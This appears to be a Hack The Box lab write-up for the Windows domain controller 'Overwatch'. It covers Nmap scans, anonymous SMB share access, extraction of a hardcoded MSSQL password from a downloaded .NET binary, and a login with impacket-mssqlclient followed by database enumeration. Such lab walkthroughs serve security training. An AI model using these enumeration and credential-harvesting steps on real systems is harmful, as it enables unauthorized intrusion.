# Overwatch

<img width="100" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ovlogo.png" />

## Windows - Medium

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt`

The results from the scan:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov1.png" />



```
┌──(kali㉿kali)-[~/HTB/Boxes/Overwatch]
└─$ sudo nmap -sC -sV -p- 10.129.XXX.XXX -oN nmap_full.txt
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-16 12:24 +0000
Stats: 0:00:01 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 0.12% done
Stats: 0:00:01 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 0.12% done
Nmap scan report for overwatch.htb (10.129.XXX.XXX)
Host is up (0.033s latency).
Not shown: 65514 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  tcpwrapped
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-03-16 12:28:17Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: overwatch.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: overwatch.htb, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=S200401.overwatch.htb
| Not valid before: 2025-12-07T15:16:06
|_Not valid after:  2026-06-08T15:16:06
| rdp-ntlm-info: 
|   Target_Name: OVERWATCH
|   NetBIOS_Domain_Name: OVERWATCH
|   NetBIOS_Computer_Name: S200401
|   DNS_Domain_Name: overwatch.htb
|   DNS_Computer_Name: S200401.overwatch.htb
|   DNS_Tree_Name: overwatch.htb
|   Product_Version: 10.0.20348
|_  System_Time: 2026-03-16T12:29:06+00:00
|_ssl-date: 2026-03-16T12:29:46+00:00; 0s from scanner time.
6520/tcp  open  ms-sql-s      Microsoft SQL Server 2022 16.00.1000.00; RTM
|_ssl-date: 2026-03-16T12:29:46+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-03-16T12:20:27
|_Not valid after:  2056-03-16T12:20:27
| ms-sql-ntlm-info: 
|   10.129.XXX.XXX:6520: 
|     Target_Name: OVERWATCH
|     NetBIOS_Domain_Name: OVERWATCH
|     NetBIOS_Computer_Name: S200401
|     DNS_Domain_Name: overwatch.htb
|     DNS_Computer_Name: S200401.overwatch.htb
|     DNS_Tree_Name: overwatch.htb
|_    Product_Version: 10.0.20348
| ms-sql-info: 
|   10.129.XXX.XXX:6520: 
|     Version: 
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 6520
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
51813/tcp open  msrpc         Microsoft Windows RPC
54212/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
54213/tcp open  msrpc         Microsoft Windows RPC
54219/tcp open  msrpc         Microsoft Windows RPC
59880/tcp open  tcpwrapped
Service Info: Host: S200401; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-03-16T12:29:07
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 300.15 seconds

```

### UDP Port Scan:

We run this Nmap scan on our target IP to identify which UDP ports are open.

`sudo nmap -sU --top-ports 100 -sV 10.129.XXX.XXX`

The results from the scan:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov2.png" />

```
┌──(kali㉿kali)-[~/HTB/Boxes/Overwatch]
└─$ sudo nmap -sU --top-ports 100 -sV 10.129.XXX.XXX
[sudo] password for kali: 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-16 12:24 +0000
Nmap scan report for overwatch.htb (10.129.XXX.XXX)
Host is up (0.028s latency).
Not shown: 97 open|filtered udp ports (no-response)
PORT    STATE SERVICE      VERSION
53/udp  open  domain       (generic dns response: NOTIMP)
88/udp  open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-03-16 12:24:42Z)
123/udp open  ntp          NTP v3
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port53-UDP:V=7.98%I=7%D=3/16%Time=69B7F69A%P=x86_64-pc-linux-gnu%r(DNS-
SF:SD,2E,"\0\0\x80\x82\0\x01\0\0\0\0\0\0\t_services\x07_dns-sd\x04_udp\x05
SF:local\0\0\x0c\0\x01")%r(RPCCheck,28,"r\xfe\x9d\x04\0\0\0\0\0\0\0\x02\0\
SF:x01\x86\xa0\0\x01\x97\|\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0")%r(NBT
SF:Stat,32,"\x80\xf0\x80\x82\0\x01\0\0\0\0\0\0\x20CKAAAAAAAAAAAAAAAAAAAAAA
SF:AAAAAAAA\0\0!\0\x01");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 529.59 seconds

```

### Open ports:

| **Port** | **Service** |
|----------|-------------|
| **53**/tcp | tcpwrapped | 
| **88**/tcp | kerberos-sec |
| **135**/tcp | msrpc | 
| **139**/tcp | netbios-ssn | 
| **389**/tcp | ldap |
| **445**/tcp | microsoft-ds? |
| **464**/tcp | kpasswd5? |
| **593**/tcp | ncacn_http |
| **636**/tcp | tcpwrapped |
| **3268**/tcp | ldap |
| **3269**/tcp | tcpwrapped |
| **3389**/tcp | ms-wbt-server |
| **9389**/tcp | mc-nmf |
| **49664**/tcp | msrpc |
| **49668**/tcp | msrpc |
| **51813**/tcp | msrpc |
| **54212**/tcp | ncacn_http |
| **54213**/tcp | msrpc |
| **54219**/tcp | msrpc |
| **59880**/tcp | tcpwrapped |
| **53**/udp | domain |
| **88**/udp | kerberos-sec |
| **123**/udp | ntp |

- This box is a Windows Domain Controller (`overwatch.htb`, hostname `S200401.overwatch.htb`).
- Primary attack surfaces: **SMB** (for shares/user enumeration), **LDAP** (for directory reconnaissance), **Kerberos** (for roasting attacks), and **MSSQL** on a high port (6520) which is unusual and likely the foothold.
- We'll start by enumerating valid usernames (via SMB null session, LDAP anonymous, or Kerberos pre-auth), then check for weak SQL credentials, accessible shares, or ASREPRoastable accounts.

We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.XXX.XXX overwatch.htb s200401.overwatch.htb" | sudo tee -a /etc/hosts`

- We then attempt to list smb shares using null session:

```
smbclient -L //10.129.XXX.XXX -N
```

This returns all shares:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov3.png" />

```
┌──(kali㉿kali)-[~/HTB/Boxes/Overwatch]
└─$ smbclient -L //10.129.XXX.XXX -N

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share 
        software$       Disk      
        SYSVOL          Disk      Logon server share 
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.XXX.XXX failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available

```

- The only share we have access to appears to be the `software$` share. We attempt to access it:

```
smbclient -L //10.129.XXX.XXX/software$ -N
```

We list all files within this share to find anything interesting:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov4.png" />


- We download some of the interesting files within this share to analyze for any credentials, configuration, or vulnerabilities:

```
smbclient //10.129.244.81/software$ -N
cd Monitoring
mget overwatch.exe overwatch.exe.config overwatch.pdb
mget EntityFramework.dll System.Data.SQLite.dll
```

- We then try to extract readable text for clues on the files we downloaded:

```
strings overwatch.exe | grep -iE "password|connection|sql|overwatch"
```

- From this we find references to `IMonitoringService`, `StartMonitoring`, `KillProcess`, and a PDB path pointing to `C:\Users\Administrator\source\...`.

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov5.png" />

- We then do the same for the `overwatch.pdb` file:

```
strings overwatch.pdb | grep -iE "source|path|function"
```

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov6.png" />

PDB files usually contain debug paths and symbols; they revealed the source file names (`MonitoringService.cs`, `Program.cs`) and confirm the build environment.

- We then attempt to dissasemble the Executable with `monodis`:

```
sudo apt install mono-utils
monodis --output=overwatch.il overwatch.exe
grep -A10 -B10 "connectionString" overwatch.il
```

Without a full compiler, `monodis` gives IL code, allowing us to search for hardcoded strings and method logic.

In the `.ctor` (constructor) of `MonitoringService`, we found:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov7.png" />

```
ldstr "Server=localhost;Database=SecurityLogs;User Id=sqlsvc;Password=TI0LKcfHzZw1Vv;"
```

- We then test the MSSQL credentials:

```
impacket-mssqlclient overwatch.htb/sqlsvc:TI0LKcfHzZw1Vv@10.129.244.81 -port 6520
```
The target has MSSQL on port 6520; the discovered credentials might give us a database shell.

The result is a failed login with error: `Login failed for user 'sqlsvc'`

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov8.png" />

- We try Windows authentication mode for MSSQL:

```
impacket-mssqlclient overwatch.htb/sqlsvc:TI0LKcfHzZw1Vv@10.129.244.81 -port 6520 -windows-auth
```

This gets us a shell for the MSSQL service:

<img width="500" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Overwatch/images/ov9.png" />


```
SQL (OVERWATCH\sqlsvc  guest@master)> SELECT DB_NAME() AS CurrentDB, USER_NAME() AS CurrentUser, SYSTEM_USER AS Login;
CurrentDB   CurrentUser   Login              
---------   -----------   ----------------   
master      guest         OVERWATCH\sqlsvc
```

```
SQL (OVERWATCH\sqlsvc  guest@master)> SELECT name FROM sys.databases WHERE HAS_DBACCESS(name) = 1;
name        
---------   
master      
tempdb      
msdb        
overwatch 
```

```
SQL (OVERWATCH\sqlsvc  guest@master)> USE overwatch;
ENVCHANGE(DATABASE): Old Value: master, New Value: overwatch
INFO(S200401\SQLEXPRESS): Line 1: Changed database context to 'overwatch'.
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> SELECT USER_NAME() AS DBUser;
DBUser   
------   
dbo
```

```
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE='BASE TABLE';
TABLE_NAME   
----------   
Eventlog 
```

```
SQL (OVERWATCH\sqlsvc  guest@master)> SELECT permission_name FROM sys.fn_my_permissions(NULL, 'SERVER');
permission_name     
-----------------   
CONNECT SQL         
VIEW ANY DATABASE 
```
